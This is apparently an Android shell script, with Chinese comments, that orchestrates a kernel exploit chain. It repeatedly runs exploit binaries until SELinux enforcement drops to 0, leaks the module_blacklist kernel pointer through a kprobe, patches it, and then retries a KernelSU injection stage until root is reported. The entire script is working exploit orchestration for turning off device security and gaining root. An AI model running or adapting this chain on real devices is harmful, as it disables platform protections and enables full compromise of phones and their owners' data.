#!/system/bin/sh
# 143204 App 版 --run 全链编排：enforce → (blacklist) → p2_ksu6
cd /data/local/tmp || exit 1
chmod 755 ./p2_enforce.exe ./p2_mb.exe ./p2_ksu6.exe ./p2_trace.sh 2>/dev/null

# CAPEFF 置满后该 shell 的 sleep 会报 inaccessible，用 /proc/uptime 自旋等 1s
nap() {
    _t0=$(cut -d. -f1 /proc/uptime)
    while :; do
        _t1=$(cut -d. -f1 /proc/uptime)
        [ $((_t1 - _t0)) -ge 1 ] && break
    done
}

echo "APP_RUN_START"
# 与 host 全链一致：等开机满 45s 再开工（刚重启时跑最容易 panic）
while :; do
    read up _ < /proc/uptime
    up=${up%.*}
    [ "$up" -ge 45 ] && break
    echo "APP_RUN_WAIT_UPTIME uptime=$up (<45，再等 2s)"
    sleep 2
done
echo "APP_RUN_UP=$up"
sh p2_trace.sh > /dev/null 2>&1
echo "ENFORCE_BEFORE=$(cat /sys/fs/selinux/enforce 2>/dev/null | tr -d '\n')"

enf=$(cat /sys/fs/selinux/enforce 2>/dev/null | tr -d '\n')
b=0
n=0
while [ "$enf" != "0" ] && [ $n -lt 200 ]; do
    n=$((n + 1))
    echo "ENFORCE_TRY bias=$b"
    (setsid sh -c "./p2_enforce.exe 70 $b 70 95 0 2>&1 | tee p2_enforce_app_$b.txt" < /dev/null &)
    i=0
    got=0
    while [ $i -lt 15 ]; do
        nap
        enf=$(cat /sys/fs/selinux/enforce 2>/dev/null | tr -d '\n')
        if [ "$enf" = "0" ]; then got=1; break; fi
        i=$((i + 1))
    done
    [ $got -eq 1 ] && break
    b=$((b + 1024))
done
if [ "$enf" != "0" ]; then echo "APP_RUN ENFORCE_NO_HIT b=$b"; exit 1; fi
echo "ENFORCE_HIT bias=$b"

T=/sys/kernel/tracing
# 与 host run_fullchain_332.ps1 同序：不先关 tracing、不 sync
echo 'p:irq/mb do_filp_open mb=@module_blacklist:u64' >> $T/kprobe_events
echo 1 > $T/events/irq/enable
echo 1 > $T/tracing_on
cat /proc/version > /dev/null
sleep 1
echo 0 > $T/tracing_on
echo 0 > $T/events/irq/enable
val=$(grep 'mb:' $T/trace | tail -1 | sed -n 's/.*mb=\([0-9][0-9]*\).*/\1/p')
[ -z "$val" ] && val=0
echo "MB_PTR=$val"
if [ "$val" != "0" ]; then
    b=$((b + 1024))
    (setsid sh -c "./p2_mb.exe 70 $b 70 95 0 $val 2>&1 | tee p2_mb_app_$b.txt" < /dev/null &)
    sleep 15
fi
echo 1 > $T/events/irq/enable
echo 1 > $T/tracing_on
echo > $T/trace

win=0
t=0
while [ $t -lt 12 ]; do
    t=$((t + 1))
    b=$((b + 1024))
    lg=p2_ksu6_app_$b.txt
    echo "KSU6_TRY bias=$b"
    (setsid sh -c "./p2_ksu6.exe 70 $b 70 95 0 2>&1 | tee $lg" < /dev/null &)
    k=0
    while [ $k -lt 30 ]; do
        nap
        if grep -q 'KSU_INPROC_KSUFD rc=0' $lg 2>/dev/null; then win=1; break; fi
        if grep -q QUARANTINE $lg 2>/dev/null; then break; fi
        k=$((k + 1))
    done
    [ $win -eq 1 ] && break
done
if [ $win -eq 1 ]; then
    echo "KSU_STATE READY"
    echo "APP_RUN_SUCCESS bias=$b"
    sync
    exit 0
fi
echo "KSU_STATE FAIL"
echo "APP_RUN_FAIL b=$b"
exit 1
